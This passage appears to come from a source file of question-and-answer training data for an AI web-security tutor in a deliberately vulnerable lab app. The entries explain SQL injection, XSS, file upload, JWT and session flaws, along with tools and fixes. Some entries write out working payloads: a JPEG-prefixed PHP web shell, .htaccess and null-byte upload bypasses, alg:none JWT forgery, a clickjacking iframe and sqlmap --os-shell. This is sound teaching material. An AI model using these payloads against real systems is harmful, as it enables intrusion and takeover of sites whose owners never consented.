  q("File Gallery","How do I test for IDOR in file downloads?",
    "Step 1: Upload a file as raul. Note the file ID in the URL (e.g. /gallery/download/3). Step 2: Log out and log in as luca. Step 3: Navigate to /gallery/download/3. Step 4: If you can download raul's file, IDOR is confirmed. Step 5: Try incrementing: /gallery/download/1, /gallery/download/2, etc. Step 6: In Burp Intruder, automate this from 1 to 100 to get every file ever uploaded."),

  #More file upload
  q("File Upload","What is a .htaccess upload attack?",
    "On Apache servers, if you can upload a .htaccess file to a directory, you can change how Apache handles files in that directory. Example .htaccess: AddType application/x-httpd-php .jpg This makes Apache execute .jpg files as PHP. Now upload a file named shell.jpg containing PHP code. Apache runs it as PHP. This technique bypasses extension-based filters that block .php but allow .jpg."),
  q("File Upload","What is a null byte injection in file uploads?",
    "A null byte (%00) terminates strings in C-based languages. If a PHP app checks extensions with: if(substr($filename, -4) === '.jpg') then you can upload shell.php%00.jpg. The PHP string function reads up to the null byte and sees .php%00.jpg as ending in .jpg (passes the check). But when the OS saves the file, the null byte terminates the name and it saves as shell.php. This works in older PHP versions (< 5.3.4)."),
  q("File Upload","How do magic bytes check work?",
    "Every file format has a magic byte signature at the start of the file. JPEG starts with FF D8 FF. PNG starts with 89 50 4E 47. GIF starts with 47 49 46 38 (GIF8). The server reads the first few bytes of the file content (not the extension or header) to verify the type. To bypass: prepend the real magic bytes to a PHP shell: FF D8 FF <?php system($_GET['cmd']); ?>. The file looks like a JPEG but contains PHP code after the header."),
  q("File Upload","What is a zip slip vulnerability?",
    "Zip slip is a form of path traversal via archive extraction. If an app extracts a .zip file and the archive contains a file named ../../etc/cron.d/backdoor, the extraction writes to that path outside the intended directory. An attacker crafts a malicious zip with traversal filenames. The result can be writing files to arbitrary locations including overwriting system cron jobs. Fix: check each path in the archive before extraction."),
  q("File Gallery","How can a stored file lead to XSS?",
    "If the app serves uploaded files directly with their original MIME type and you upload an HTML file: the browser renders it as a real HTML page. If you include scripts in that HTML, they execute in the app's origin. This is stored XSS via file upload. Even without .html extension — an SVG file (image/svg+xml) can contain JavaScript. Fix: always serve uploads as Content-Disposition: attachment, or validate and sanitize file content."),

  #More session/auth
  q("Login Page","What is session prediction?",
    "Session prediction is when an attacker can guess or calculate another user's session ID. If session IDs are sequential numbers (session=1, session=2...) or based on the username and timestamp, an attacker can calculate valid session IDs without stealing them. Secure session IDs must be: at least 128 bits, cryptographically random, unguessable from any observable pattern. Node.js express-session generates secure random IDs by default."),
  q("Login Page","What is a logout vulnerability?",
    "A proper logout must: invalidate the session on the server (req.session.destroy()), delete the session cookie in the browser (cookie with past expiry date), and for JWT-based auth, add the token to a blocklist. The vulnerable app's logout only removes the cookie client-side — the server session still exists. An attacker who captured the session cookie can continue using it after the victim logs out, because the server still accepts it."),
  q("Dashboard","What is JWT (JSON Web Token) and its security risks?",
    "JWT is a compact, self-contained token used for authentication. It has three parts: header, payload, signature — all base64 encoded. The server signs it with a secret; clients prove identity by presenting the token. Security risks: none algorithm attack (change alg:none to skip signature verification), weak secrets (bruteforceable), sensitive data in payload (it is only encoded, not encrypted), no revocation (cannot invalidate a token before it expires)."),
  q("Login Page","What is the none algorithm JWT attack?",
    "Some JWT libraries accept alg:none as valid, meaning no signature verification. Step 1: Decode the JWT (base64). Step 2: Change the payload: set role to admin or id to 1. Step 3: Change the header alg to 'none'. Step 4: Remove the signature. Step 5: Send the modified token. The vulnerable server accepts it without verification. This is a critical auth bypass. Fix: never accept unsigned tokens; explicitly disallow alg:none."),
  q("Login Page","What is password reset token security?",
    "Password reset tokens must be: cryptographically random (not sequential), long enough (at least 128 bits), expire quickly (15-60 minutes), single-use (invalidated after use), tied to a specific account. A weak reset token like a timestamp or user ID lets attackers guess valid tokens. Requesting a reset for a victim's email and quickly guessing the sequential token is a real attack. The secure version generates a crypto.randomBytes(32) token."),

  #More brute force
  q("Login Page","What is a hybrid brute force attack?",
    "Hybrid attacks combine dictionary words with mutations: adding numbers (password1, password2013), adding symbols (password!), capitalizing first letter (Password), adding years (admin2023). These are much more effective than pure dictionary attacks because many people modify common words. Hashcat supports hybrid attacks with rule files that define common mutations. Most real-world cracked passwords follow predictable patterns."),
  q("Login Page","How do I use CeWL to generate a custom wordlist?",
    "CeWL crawls a website and builds a wordlist from words found on the site. Usage: cewl http://localhost:3001 -w wordlist.txt CeWL collects words from all pages, potentially including the company name, product names, and technical terms. People often use company-related words in passwords. This custom wordlist is more effective against a specific target than generic lists like rockyou.txt."),
  q("Login Page","What is the Burp Intruder sniper attack type?",
    "Sniper uses one payload list and one position. Each payload is tried at the marked position. Use it for: username enumeration (try many usernames with a fixed password), password brute force (try many passwords with a known username), or ID enumeration. It is the most common Intruder mode. Pitchfork uses two lists in parallel (one username + one password per request). Cluster Bomb tests all combinations (all usernames × all passwords)."),
  q("Login Page","What is the difference between online and offline brute force?",
    "Online brute force attacks the login form directly over the network — limited by rate limiting and network latency. Offline brute force cracks password hashes after stealing the database — done on local hardware at maximum speed. A GPU cracking rig can try billions of MD5 hashes per second offline. This is why strong hashing (bcrypt) matters even if you have perfect rate limiting on the login form — if the database is ever stolen, weak hashes are cracked instantly."),

  #More tools - ZAP
  q("Dashboard","What is the ZAP HUD (Heads Up Display)?",
    "The ZAP HUD is an in-browser overlay that lets you test sites without leaving your browser. When you enable it and browse through ZAP's proxy, the HUD overlays testing tools directly on the page: attack buttons, alerts in real time, form submission controls. It is ideal for beginners who find the ZAP desktop interface confusing. Enable it in ZAP Settings > HUD."),
  q("Dashboard","How do I set ZAP to scan only specific pages?",
    "Step 1: In ZAP go to Analyze > Scan Policy Manager. Step 2: Create a custom scan policy with specific tests enabled or disabled. Step 3: In the Active Scan dialog, select your custom policy. Step 4: Right-click a specific URL in Site Map and choose Active Scan to scan only that URL and its children. This is useful when you only want to test the login page or the search endpoint without scanning the entire application."),
  q("Dashboard","How do I exclude URLs from a ZAP scan?",
    "In ZAP: right-click any URL in the Sites panel and choose Exclude from > Active Scan (or Spider). Or go to Analyze > Exclude from Active Scan and add a regex pattern. Common exclusions: /logout (would log ZAP out mid-scan), /delete/* (would delete all content), admin user deletion endpoints. Excluding destructive endpoints prevents ZAP from accidentally breaking the test environment."),
  q("Dashboard","What is a ZAP scan policy?",
    "A scan policy defines which tests ZAP runs and how aggressively. The default policy runs all tests at medium strength. Custom policies let you: enable only SQL injection tests (faster scan for a specific check), increase strength for tests you care about most, or reduce strength to avoid crashing fragile apps. Access via Analyze > Scan Policy Manager. For this lab, the default policy works well."),
  q("Dashboard","How do I use ZAP context for authentication?",
    "Step 1: Log in to the app manually in ZAP's browser. Step 2: In ZAP, right-click the site and Include in Context. Step 3: In Context properties, set Authentication to Form-based and specify the login URL, username, password parameters, and logged-in/logged-out indicators (a string only visible when logged in/out). Step 4: ZAP automatically re-authenticates when it detects it has been logged out during scanning."),

  #More tools - Burp
  q("Dashboard","What is Burp Suite Scanner in the Pro version?",
    "Burp Pro's scanner actively sends attack payloads and reports confirmed vulnerabilities with evidence. It finds: SQL injection, XSS, command injection, XXE, SSRF, open redirects, path traversal, and more. It also does passive scanning as you browse. The Community edition only passively flags obvious issues. For automated scanning without Burp Pro, use OWASP ZAP. In this lab Burp Community + manual testing is the recommended approach."),
  q("Dashboard","What is Burp Suite's target scope?",
    "Target scope limits Burp to only capture, spider, and scan your specific target. Without scope, Burp captures all browser traffic including Google searches, analytics calls, etc. Set scope: Target > Scope > Add your target URL. Then in Proxy Options, enable 'Drop all requests outside scope.' This keeps your History clean and prevents accidentally attacking sites you did not intend to test."),
  q("Dashboard","What is the Burp Suite Comparer?",
    "Comparer shows a side-by-side diff of two requests or responses. Use it to: compare a normal login response with a successful SQL injection response (see what changed), compare two users' profile responses to find IDOR differences, or analyze what changes when you modify a parameter. Send items from History to Comparer by right-clicking them. It highlights differences in both words and bytes."),
  q("Login Page","How do I use Burp to test for username enumeration?",
    "Step 1: Capture a POST /login request. Step 2: Send to Intruder. Step 3: Mark the username field as the payload position (keep password as wrong). Step 4: Load a username wordlist. Step 5: Start attack. Step 6: Look at response length — if one response is longer or shorter (different error message), that username exists. Step 7: Sort by Length column. A secure app returns the same length for all failed attempts."),
  q("Dashboard","What is Burp Match and Replace?",
    "Match and Replace automatically modifies requests or responses as they pass through Burp. Use cases: automatically replace a role value (user → admin) in every request to test for privilege escalation, strip security headers from responses to test client-side defences, replace your session cookie with another user's to test IDOR, or add a custom header to every request. Set rules in Proxy > Options > Match and Replace."),

  #More tools - SQLMap
  q("Login Page","How do I use SQLMap with cookies for authenticated testing?",
    "Step 1: Log in to the app and copy your session cookie from DevTools. Step 2: Run: sqlmap -u 'http://localhost:3001/dashboard' --cookie='session=YOUR_COOKIE_HERE' --dbs --batch Step 3: SQLMap sends your cookie with every request, staying authenticated. Step 4: This lets you test endpoints only accessible after login. Always test with both unauthenticated and authenticated sessions — some endpoints are only reachable when logged in."),
  q("Search Page","What does SQLMap --os-shell do?",
    "If the database has FILE privilege and the web server is writable, SQLMap can automatically upload a web shell and give you an interactive shell: sqlmap -u 'URL' --os-shell. SQLMap tries to write a file to the web root automatically and gives you a prompt to run commands. This works on MySQL with FILE privilege on Windows/Linux Apache servers. SQLite does not support it. In this app it will fail because SQLite lacks FILE privilege."),
  q("Search Page","How do I speed up SQLMap scanning?",
    "Flags to increase speed: --threads=10 (run 10 parallel requests), --technique=EU (test only error-based and UNION, skip slow blind), --level=1 (minimum tests), --smart (only test parameters that look injectable). For extracting data faster: --fresh-queries (no cache), --dump-format=CSV (faster write). Against a local app like this lab, default speed is fine. Against remote targets, --threads is the most effective speedup."),
  q("Search Page","What does SQLMap output when injection is found?",
    "SQLMap prints in green: [INFO] GET parameter 'q' is 'Generic UNION query (NULL) - 3 to 4 columns' injectable. Then: sqlmap identified the following injection point(s) with a total of N HTTP(s) requests. It shows: Parameter, Type, Title, Payload. Save the full output: sqlmap ... -output-dir=./sqlmap-output. The output directory contains a full log of every test and finding."),

  #Vulnerable app specific
  q("Dashboard","What test accounts are available in the vulnerable app?",
    "Three accounts are pre-seeded: admin (password: admin123) is the administrator with access to /admin and all user data. raul (password: password123) is a regular user. luca (password: qwerty) is another regular user. Use admin for admin panel tests and privilege escalation. Use raul and luca to test IDOR — log in as one and try to access the other's posts and profile. All passwords are stored in plaintext."),
  q("Admin Panel","What is on the admin panel at /admin?",
    "The admin panel shows: a table of all registered users with their usernames, emails, and plaintext passwords. A delete button for each user. Access to all user files. This page is accessible to any logged-in user (not just admins) due to broken access control. In a real application an admin panel would never show plaintext passwords — they would be hashed and the admin would not be able to see them at all."),
  q("Dashboard","What is the guest login feature?",
    "The guest login lets you explore the app without registering. It creates a temporary session with limited permissions — you can view posts and the search page but cannot create posts, upload files, or access the profile editor. It is useful for quickly demonstrating read-only vulnerabilities like reflected XSS on the search page or SQL injection without setting up accounts. Log in at /login by clicking the guest button."),
  q("Dashboard","What vulnerability exists in the visible error messages?",
    "The vulnerable app shows full database error messages, stack traces with file paths, and different error messages for wrong username vs wrong password. Each piece of information helps an attacker: error messages reveal the database type (SQLite) and query structure, stack traces show file paths and library versions, and differentiated login errors enable username enumeration. The secure version returns generic messages for all errors."),
  q("File Upload","What file types does the vulnerable app accept for upload?",
    "The vulnerable app accepts any file type with no restriction. You can upload: .exe malware, .php web shells, .html phishing pages, .js scripts, .zip archives, .pdf documents — everything is accepted. The only 'check' is the filename, which is stored as-is and used as the URL path. The secure version uses an allowlist of .jpg, .jpeg, .png, .gif, and .pdf only, with MIME type verification of actual file content."),
  q("Dashboard","How does the CVSS dashboard work in the app?",
    "The CVSS dashboard is a floating badge on every page that tracks your exploit progress for the current session. It detects when you: bypass login with SQL injection (CVSS 9.8), trigger XSS in a post or comment (CVSS 8.8), upload a dangerous file type (CVSS 9.8), access /admin as a non-admin user (CVSS 9.1), or successfully perform IDOR (CVSS 7.5). Click the badge to see the full list of exploits you have triggered and their severity ratings."),
  q("Search Page","What does the search page query look like in the vulnerable app's code?",
    "The vulnerable app builds the search query by string concatenation: const query = 'SELECT * FROM posts WHERE title LIKE \"%' + searchTerm + '%\"' This puts the user's input directly inside the SQL string. If you search for ', the query breaks: SELECT * FROM posts WHERE title LIKE \"%'%\" — the unmatched quote causes a database error. The secure version uses: db.all('SELECT * FROM posts WHERE title LIKE ?', ['%' + searchTerm + '%'])."),
  q("New Post","How does post creation work in the vulnerable app?",
    "In the vulnerable app, the post content is saved to the database without sanitization. The HTML template renders it using raw unescaped EJS output — the content is placed directly into the HTML without encoding. This means any HTML or JavaScript in the content is rendered and executed by the browser. The secure version sanitizes with DOMPurify before saving AND uses HTML-escaped EJS output when rendering, applying two independent defences."),

  #Secure vs vulnerable comparison
  q("Login Page","What is the code difference between vulnerable and secure login?",
    "Vulnerable: const user = db.get('SELECT * FROM users WHERE username=\"'+username+'\" AND password=\"'+password+'\"') — string concatenation. Secure: db.get('SELECT * FROM users WHERE username = ? AND password_hash = ?', [username, passwordHash]) — parameterized query with bcrypt hash comparison. One line difference prevents SQL injection entirely. The vulnerable version is also vulnerable to timing attacks because string comparison is not constant-time; bcrypt.compare() is."),
  q("New Post","What is the code difference between vulnerable and secure post rendering?",
    "The vulnerable EJS template uses the raw unescaped output tag (percent-dash) which renders HTML directly without encoding. The secure EJS template uses the standard escaped output tag (percent-equals) which HTML-encodes special characters. So a script tag in the vulnerable version renders as an executable script. In the secure version it renders as literal text which is displayed but not executed. Plus DOMPurify strips malicious content before it is even stored."),
  q("File Upload","What is the code difference between vulnerable and secure upload?",
    "Vulnerable: app.use(multer({dest: 'uploads/'}).single('file')) — accepts everything, uses original filename. Secure: multer with fileFilter that checks extension against allowlist ['jpg','jpeg','png','gif','pdf'], checks file magic bytes, limits size to 5MB, and uses filename: () => uuid() + ext to generate random names. Four separate checks vs zero checks."),
  q("Admin Panel","What is the code difference between vulnerable and secure admin access?",
    "Vulnerable middleware: if (!req.session.userId) return res.redirect('/login') — only checks if logged in. Secure middleware: if (!req.session.userId || req.session.role !== 'admin') return res.status(403).render('error') — checks login AND admin role. One extra condition changes a broken access control vulnerability into proper role-based authorization. The role is read from the server-side session, not from anything the user can modify."),

  #More OWASP / theory
  q("Dashboard","What is A06 Vulnerable and Outdated Components?",
    "A06 covers using libraries, frameworks, or other software with known security vulnerabilities. An attacker checks what versions you are running (from error messages, headers, or package.json) and looks up CVEs (Common Vulnerabilities and Exposures) for those versions. Example: Log4Shell (CVE-2021-44228) affected millions of Java applications using Log4j 2. Fix: keep dependencies updated, use npm audit or snyk, remove unused packages."),
  q("Dashboard","What is A08 Software and Data Integrity Failures?",
    "A08 covers cases where the application makes decisions based on data whose integrity has not been verified. Examples: downloading and executing CI/CD updates without signature verification, trusting JWT tokens without verifying the signature, auto-updating from a compromised CDN. The Log4Shell and SolarWinds supply chain attacks are A08 examples. Fix: verify signatures, use sub-resource integrity for CDN assets, review code in CI/CD pipelines."),
  q("Dashboard","What is A09 Security Logging and Monitoring Failures?",
    "A09 covers insufficient logging so that attacks go undetected. Without logs you cannot: detect an ongoing attack, investigate a breach after the fact, or meet compliance requirements. What to log: all login attempts (success and failure), privilege escalation attempts, access control failures, SQL errors (which indicate injection attempts), file upload events. The vulnerable app logs almost nothing — an attacker could dump the entire database and leave no trace."),
  q("Dashboard","What is A10 Server-Side Request Forgery (SSRF)?",
    "SSRF is when the server makes HTTP requests to URLs specified by the user. An attacker can use this to reach internal services: http://localhost:8080/admin, http://169.254.169.254/latest/meta-data/ (AWS metadata), or internal databases. The server makes the request from its own network, bypassing firewalls. Fix: allowlist allowed destinations, never use user input as full URLs, use a SSRF-specific library for URL validation."),
  q("Dashboard","What is the PTES (Penetration Testing Execution Standard)?",
    "PTES defines a standard methodology for penetration tests with 7 phases: 1) Pre-engagement (scope, rules), 2) Intelligence gathering (recon), 3) Threat modelling, 4) Vulnerability analysis, 5) Exploitation, 6) Post-exploitation, 7) Reporting. This lab covers phases 2-6. The OWASP Testing Guide is a more detailed methodology specifically for web applications covering 90+ test cases organized by category."),
  q("Dashboard","What is CVE and how are vulnerabilities tracked?",
    "CVE (Common Vulnerabilities and Exposures) is a public database of known security vulnerabilities, each with a unique ID like CVE-2021-44228 (Log4Shell). Each CVE has a CVSS score, description, affected versions, and links to patches. You can look up CVEs at cve.mitre.org or nvd.nist.gov. When you find a known library version, search for CVEs for that version to find exploits that already exist. This is A06 Vulnerable Components in action."),
  q("Dashboard","What is the bug bounty process?",
    "Bug bounty programs pay security researchers to find and report vulnerabilities. Process: 1) Find the program's scope and rules (what is allowed to test). 2) Find a vulnerability. 3) Write a clear report with steps to reproduce, impact, and CVSS score. 4) Submit through the program's platform (HackerOne, Bugcrowd). 5) Wait for triage and payout. Payouts range from $100 for low severity to $1M+ for critical remote code execution on major platforms."),
  q("Dashboard","What is the difference between black box, grey box, and white box testing?",
    "Black box: tester has no internal knowledge, simulates an external attacker — maximum realism, slowest. Grey box: tester has partial knowledge (user account, some docs) — realistic and efficient, most common for web apps. White box: tester has full access to source code and architecture — finds the most bugs, fastest, used when thoroughness matters more than realism. This lab is grey box: you have user credentials but not the source code documentation."),
  q("Dashboard","What is SAST vs DAST?",
    "SAST (Static Application Security Testing): analyses source code without running it. Finds: SQL injection patterns, hard-coded credentials, vulnerable functions. Tools: Semgrep, Checkmarx, SonarQube. DAST (Dynamic Application Security Testing): tests the running application. Finds: XSS, SQL injection, auth issues, CSRF — from the attacker's perspective. Tools: OWASP ZAP, Burp Scanner. SAST catches issues during development; DAST validates the deployed application. Both are needed."),
  q("Dashboard","What is an attack surface?",
    "The attack surface is the sum of all points where an attacker can try to enter or extract data from the application. For a web app: every HTTP endpoint, every form field, every URL parameter, every HTTP header, every cookie, every file upload. A larger attack surface means more potential vulnerabilities. Reducing attack surface (removing unneeded features, disabling unused endpoints) is a security best practice called attack surface reduction."),

  #Additional remediation Q&A
  q("Login Page","What is the complete fix for all login page vulnerabilities?",
    "Complete fix list for the login page: 1) Use parameterized queries (fixes SQL injection). 2) Hash passwords with bcrypt (fixes plaintext storage). 3) Rate limit to 5 attempts per 15 minutes (fixes brute force). 4) Regenerate session ID on login (fixes session fixation). 5) Set HttpOnly, Secure, SameSite=strict on session cookie (fixes session hijacking and CSRF). 6) Return generic error message for all failures (fixes username enumeration). 7) Use HTTPS (required for Secure cookie). Implementing all seven together closes every attack vector on this page."),
  q("New Post","What is the complete fix for stored XSS?",
    "Complete fix: 1) Sanitize input on save using DOMPurify or a server-side equivalent (prevents storage of malicious HTML). 2) Use output encoding when rendering: escape all HTML special characters (< > & \" ') or use a templating engine that auto-escapes like EJS with <%=. 3) Set Content-Security-Policy header to block inline scripts even if sanitization fails. 4) Set X-Content-Type-Options: nosniff. Using all three layers means an attacker must bypass all of them simultaneously — practically impossible."),
  q("File Upload","What is the complete fix for unrestricted file upload?",
    "Complete fix: 1) Extension allowlist — only allow .jpg, .jpeg, .png, .gif, .pdf. 2) MIME type verification by reading magic bytes (not the Content-Type header). 3) File size limit (5MB). 4) Random UUID filename — discard original name entirely. 5) Serve files as Content-Disposition: attachment (prevents browser execution). 6) Store uploads outside the web root if possible (not directly accessible via URL). 7) Scan with antivirus for malware. All seven layers together prevent every known upload attack vector."),
  q("Dashboard","What are the top 5 most impactful changes to secure this app?",
    "Ranked by impact: 1) Parameterize all SQL queries — eliminates SQL injection (CVSS 9.8). 2) Hash passwords with bcrypt — protects credentials if DB is breached. 3) Validate and sanitize file uploads — prevents RCE via web shell. 4) Add server-side ownership checks — fixes all IDOR and privilege escalation. 5) Add HttpOnly and SameSite=strict to session cookies — stops session hijacking and CSRF. These five changes together address every Critical and High severity vulnerability in the application."),
  q("Dashboard","What is security by obscurity and why is it not enough?",
    "Security by obscurity means hiding how something works instead of making it actually secure. Examples: keeping source code private, using unusual port numbers, removing version headers. This does not work because: attackers can discover hidden information through error messages, timing attacks, or simply enumerating everything. Real security does not depend on secrecy about the mechanism — only the key (password/token) should be secret. This is Kerckhoffs's principle."),

  #Lab platform specific
  q("Dashboard","How does the lab platform isolation work?",
    "Each student gets their own isolated Docker container pair: one vulnerable app and one secure app. The containers are completely separate — one student's SQL injection does not affect another's database. Containers are created on demand when you click 'Start Lab' and automatically deleted after 3 hours. Your session URL (e.g. abc123-vuln.webseclab.xyz) is unique to you and not guessable. Traefik routes your HTTPS requests to your specific containers."),
  q("Dashboard","Why does the lab use Docker containers per student?",
    "Without isolation, students share a single vulnerable database. If one student runs SQLMap and dumps everything, another student's data is exposed. If one student deletes all posts, the lab is broken for everyone. Per-container isolation means: each student starts with a clean, unmodified database, one student's actions cannot affect others, containers are throwaway and reset to default state for each session, and the platform can support dozens of concurrent students safely."),
  q("Dashboard","What is the AI security tutor in this application?",
    "The AI security tutor is an integrated chatbot that answers web security questions in context. On the hosted webseclab.xyz platform it uses the OpenRouter API (cloud AI). If you run the application locally, it uses a fine-tuned flan-t5 model trained specifically on web security questions about this application. The tutor explains vulnerabilities, suggests next testing steps, and helps understand attack results without leaving the application."),
  q("Dashboard","What is the difference between webseclab.xyz hosted and local deployment?",
    "Hosted (webseclab.xyz): no installation needed, instant start, sessions last 3 hours, uses cloud AI (OpenRouter), always up-to-date. Local deployment: clone the repo and run docker compose up, persistent until you stop it, uses the locally trained AI model, works offline, can modify the code. Both use identical application code. The hosted version is easier for students; local is better for learning the infrastructure and training your own models."),

  #More conceptual / beginner questions
  q("Login Page","What is the difference between encoding, encryption, and hashing?",
    "Encoding: transforms data for transmission/storage, fully reversible, no key (Base64, URL encoding). Used to make data safe to transport, not to keep it secret. Encryption: scrambles data with a key, reversible only with the key (AES, RSA). Used to keep data secret. Hashing: one-way transformation, not reversible (SHA256, bcrypt). Used to verify data without storing the original. Passwords should be hashed (not encrypted) because you never need to reverse them — only verify."),
  q("Dashboard","What is the OWASP Top 10 vs SANS Top 25?",
    "OWASP Top 10: web application security risks, updated every few years, published by the Open Web Application Security Project. Covers injection, XSS, broken auth, etc. SANS/CWE Top 25: most dangerous software weaknesses, covers all software (not just web), includes buffer overflows, integer overflows, and memory corruption — common in C/C++ applications. For web development, OWASP Top 10 is the primary reference. For embedded/systems programming, SANS Top 25 is more relevant."),
  q("Dashboard","What is defense in depth vs zero trust?",
    "Defense in depth: layer multiple security controls so that if one fails, others catch the attack. Zero trust: assume breach — verify every request explicitly, do not trust based on network location. 'Never trust, always verify.' In practice: defense in depth adds more layers (WAF + parameterized queries + input validation). Zero trust removes implicit trust (require authentication and authorization for every API call, even internal services). Modern security uses both concepts."),
  q("Dashboard","How do I start learning web security from zero?",
    "Recommended path: 1) Understand how HTTP works (requests, responses, methods, headers, cookies). 2) Learn HTML, JavaScript basics (understand what browsers execute). 3) Read OWASP Top 10 — one risk per day. 4) Practice on this app — start with SQL injection on the login page. 5) Use OWASP ZAP for automated scanning. 6) Learn Burp Suite basics (proxy, repeater). 7) Try HackTheBox or TryHackMe for more practice. 8) Read PortSwigger Web Security Academy (free, excellent)."),
  q("Dashboard","What is the PortSwigger Web Security Academy?",
    "PortSwigger Web Security Academy (portswigger.net/web-security) is a free online training platform created by the makers of Burp Suite. It covers every major web vulnerability with: detailed explanations, interactive labs where you hack real vulnerable apps, and solutions. It is the best free resource for learning practical web security. Start with the SQL injection and XSS modules, which align directly with the vulnerabilities in this application."),
  q("Login Page","Why should I never test security tools on websites you do not own?",
    "Running SQLMap, Burp, or ZAP against a site you do not own is illegal in most countries regardless of intent. This is because: the Computer Fraud and Abuse Act (US), Computer Misuse Act (UK), and similar laws criminalize unauthorized access to computer systems. Even if you find a real vulnerability and report it, you can still be prosecuted without prior written permission. Always test on dedicated practice environments like this lab, TryHackMe, HackTheBox, or your own apps."),
  q("Dashboard","What is the HackerOne platform?",
    "HackerOne is the world's largest bug bounty platform connecting security researchers with companies. Companies list their bug bounty programs with scope, rules, and payouts. Researchers find vulnerabilities, write reports, and earn money. HackerOne has disclosed thousands of real vulnerabilities with full technical details — it is a great learning resource. Notable programs: Google (up to $31,337 per bug), Meta, Apple, and hundreds of others."),
  q("Dashboard","What is a security audit vs penetration test?",
    "Security audit: systematic review of policies, procedures, code, and configuration against a standard checklist. Broad coverage, less technical, often for compliance. Penetration test: simulated attack to exploit vulnerabilities. More technical, demonstrates real impact, focuses on what an attacker could actually do. An audit might note 'passwords are not properly hashed' as a checklist item. A pentest would demonstrate 'we dumped all passwords using SQL injection in 5 minutes.' Both are valuable but serve different purposes."),

  #more unique entries

  q("Login Page","How do I test the secure version login for SQL injection?",
    "Step 1: Go to the secure version login page. Step 2: Type admin'-- in the username field and anything in the password. Step 3: Click Login. Expected result: you get a generic 'Invalid username or password' message and are NOT logged in. Step 4: Check the response in Burp — no database error is shown. Step 5: Run SQLMap: sqlmap -r secure-login.txt --batch. Expected: all tested parameters do not appear to be injectable. The parameterized queries completely block the attack."),
  q("Dashboard","What is the most important single line of code to fix SQL injection?",
    "Change this vulnerable line: db.get('SELECT * FROM users WHERE username=\"' + username + '\"') To this parameterized version: db.get('SELECT * FROM users WHERE username = ?', [username]) That single change makes it impossible to inject SQL through the username field. The question mark is a placeholder — the database receives the structure and the data separately, so no amount of SQL syntax in the username can change the query structure."),
  q("Search Page","What is SQL injection impact on a real business?",
    "Real-world impact of SQL injection: 1) Data breach — all customer emails, passwords, payment info stolen. 2) GDPR fines — up to 4% of annual global revenue for data breaches (e.g. €50M fine for Google). 3) Legal liability if customer data is exposed. 4) Reputational damage — users stop trusting the service. 5) Operational disruption — if the attacker deletes or corrupts data. 6) Ransomware — attacker threatens to publish the data. SQL injection has caused some of the largest data breaches in history including Yahoo (3B accounts), Adobe, and LinkedIn."),
  q("New Post","How does the browser know a script tag is XSS and not legitimate?",
    "The browser has no way to distinguish legitimate scripts from injected ones. It runs all JavaScript it encounters in the page. This is exactly what makes XSS dangerous — the browser trusts all content from a domain equally. A Content-Security-Policy header is the only way to tell the browser 'only run scripts I explicitly approved.' Without CSP, any script that lands in the HTML is executed, whether placed there by the developer or injected by an attacker."),
  q("New Post","What is DOM clobbering?",
    "DOM clobbering is a technique where HTML elements are named in a way that overwrites JavaScript variables or properties. Example: <input id='defaultView'> can overwrite window.defaultView in some browsers. Attackers use this to manipulate JavaScript logic by controlling DOM element IDs and names. It can turn an HTML injection (where script tags are blocked) into JavaScript execution. It is an advanced technique used to bypass strict Content Security Policies."),
  q("Edit Profile","What is stored XSS in profile pictures?",
    "If the app displays a user's profile picture by directly inserting the URL into an img tag without validation, an attacker can set their avatar URL to: x onerror=alert(1)// When the page renders the img tag, it becomes: <img src='x onerror=alert(1)//'> which executes the script. Always validate that profile picture URLs start with http:// or https:// and use output encoding when inserting URLs into HTML attributes."),
  q("Dashboard","What is clickjacking on the delete account button?",
    "Step 1: Create an HTML page with an invisible iframe: <iframe src='https://your-vuln.webseclab.xyz/profile/delete' style='opacity:0.1; position:absolute; z-index:100; width:300px; height:300px;'></iframe> Step 2: Place an attractive button underneath at the exact position of the delete account button. Step 3: When the victim clicks your button, they actually click delete account in the iframe. Step 4: If the victim is logged in, their account is deleted. X-Frame-Options: DENY prevents this entirely."),
  q("Dashboard","What is a Man-in-the-Middle (MITM) attack?",
    "A MITM attack intercepts communication between two parties without either knowing. Example: on a coffee shop WiFi, the attacker runs ARP poisoning to route all traffic through their laptop. They read every HTTP request and response including login credentials and session cookies. HTTPS prevents MITM by encrypting traffic — even if intercepted, the attacker cannot read it without the private key. This is why HTTPS and the Secure cookie flag are essential."),
  q("Dashboard","What is ARP poisoning?",
    "ARP poisoning sends fake ARP (Address Resolution Protocol) responses to a local network, associating the attacker's MAC address with the router's IP. All traffic intended for the router is sent to the attacker instead. The attacker forwards it along, acting as an invisible relay. This enables MITM attacks on local networks (WiFi, LAN). Tools: Ettercap, arpspoof. Defence: dynamic ARP inspection on managed switches, using HTTPS."),
  q("Dashboard","What is SSL stripping?",
    "SSL stripping is a MITM technique where the attacker intercepts your HTTPS connection and serves you HTTP instead. You think you are on HTTPS but your traffic is unencrypted to the attacker. The attacker then forwards your requests to the real server over HTTPS. HSTS (HTTP Strict Transport Security) prevents this: once the browser sees the HSTS header, it refuses to connect over HTTP ever again, even if an attacker tries to strip SSL."),
  q("Login Page","What is two-factor authentication (2FA)?",
    "2FA requires a second proof of identity in addition to the password. Common second factors: Time-based One-Time Password (TOTP) from an authenticator app (Google Authenticator), SMS code sent to your phone, hardware key (YubiKey). 2FA defeats: brute force (the time window is too short to guess a 6-digit code), credential stuffing (stolen passwords alone are not enough), phishing (the attacker gets the password but not the 2FA code). It is the single most impactful security improvement for user accounts."),
  q("Dashboard","What is SQL injection in JSON parameters?",
    "Modern APIs accept JSON in POST bodies. If the app uses JSON parameters in SQL queries without parameterization, they are just as vulnerable. Example: POST /api/login with body {\"username\": \"admin'--\", \"password\": \"x\"}. If the server does: 'SELECT * FROM users WHERE username=\"' + req.body.username + '\"' the same injection works in JSON. SQLMap can test JSON: sqlmap -u URL --data='{\"q\":\"test\"}' --dbms=sqlite --batch."),
  q("Dashboard","What is HTTP parameter pollution?",
    "HTTP parameter pollution sends the same parameter multiple times: /search?q=test&q=<script>alert(1)</script>. Different web servers and frameworks handle duplicates differently. PHP uses the last value. Node.js may create an array. If the app uses the first value for display but the second for the query, a filter on one might not apply to the other. This can bypass WAFs and input validation that only checks the first occurrence."),
  q("Search Page","What is a second-order XSS?",
    "Second-order XSS is stored XSS with a delay — the payload is stored safely but executed later when processed differently. Example: a username <script>alert(1)</script> passes registration validation (the field is sanitized on input). But when the admin views a user list and the username is displayed without encoding, the script executes. The injection and execution are in different places and times, making it harder to detect and trace."),
  q("Login Page","What is a credential vault or secrets manager?",
